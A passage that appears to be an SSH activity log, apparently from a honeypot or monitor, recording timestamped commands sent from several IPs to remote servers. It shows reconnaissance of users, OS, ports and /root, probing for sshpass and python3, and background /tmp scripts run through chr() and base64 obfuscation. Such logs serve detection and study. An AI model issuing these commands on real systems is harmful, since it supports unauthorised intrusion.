nohup /usr/bin/python3 /tmp/r92824.py > /tmp/r92824.log 2>&1 & echo PID=$!; sleep 2; echo LOGSTART; cat /tmp/r92824.log; echo LOGEND
```

### 364. `[2026-12-14 15:06:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/bin/python3 -c "import sys;sys.path.insert(0,chr(47)+chr(116)+chr(109)+chr(112));import r92824" 2>&1 | tail -5
```

### 365. `[2026-12-14 15:07:37 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo U0VSVkVST0s= | base64 -d; /usr/bin/python3 /tmp/r92824.py & PID=$!; sleep 2; ss -ltnp | grep -E "18888|18889|python"; echo PS; cat /proc/$PID/cmdline 2>/dev/null; echo
```

### 366. `[2026-12-14 15:07:48 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo START; id; /usr/bin/python3 -c "print(21*2)"; ss -ltn | head; echo END
```

### 367. `[2026-12-14 15:08:01 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo START; id; /usr/bin/python3 -c "print(21*2)"; echo END
```

### 368. `[2026-12-14 15:08:13 CST]` `223.74.165.37` → `81.69.190.161:22`
```bash
echo START; id; /usr/bin/python3 -c "print(21*2)"; ss -ltn | tail -n +1; echo END
```

### 369. `[2026-12-14 15:08:19 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo M1; id -u; hostname; free -m|sed -n 2p; echo M2; ls /usr/bin/python3
```

### 370. `[2026-12-14 15:10:13 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo A; free -m | head -2; echo B; ls -la /root | head; echo C
```

### 371. `[2026-12-14 15:10:22 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo A; uptime; echo B; cat /etc/os-release | head -2; echo C
```

### 372. `[2026-12-14 15:10:32 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
bash -c 'echo S; id -u; cat /etc/os-release | head -1; ss -ltn | wc -l; which ssh sshpass python3; echo E
'
```

### 373. `[2026-12-14 15:10:59 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo A
```

### 374. `[2026-12-14 15:11:01 CST]` `223.74.165.37` → `81.69.190.161:22`
```bash
echo B
```

### 375. `[2026-12-14 15:11:22 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
printf ZWNobyBlY2hvMQpjYXQgL2V0Yy9vcy1yZWxlYXNlIDI+L2Rldi9udWxsIHwgaGVhZCAtMQpzcyAtbHRuIDI+L2Rldi9udWxsIHwgaGVhZCAtNAo= ZWNobyBlY2hvMQpjYXQgL2V0Yy9vcy1yZWxlYXNlIDI+L2Rldi9udWxsIHwgaGVhZCAtMQpzcyAtbHRuIDI+L2Rldi9udWxsIHwgaGVhZCAtNAo= | base64 --decode > /tmp/d2.sh; echo PUT_OK; bash /tmp/d2.sh 2>&1 | tail -30
```
**Base64 自动解码：**
```bash
echo echo1
cat /etc/os-release 2>/dev/null | head -1
ss -ltn 2>/dev/null | head -4
---
echo echo1
cat /etc/os-release 2>/dev/null | head -1
ss -ltn 2>/dev/null | head -4
```
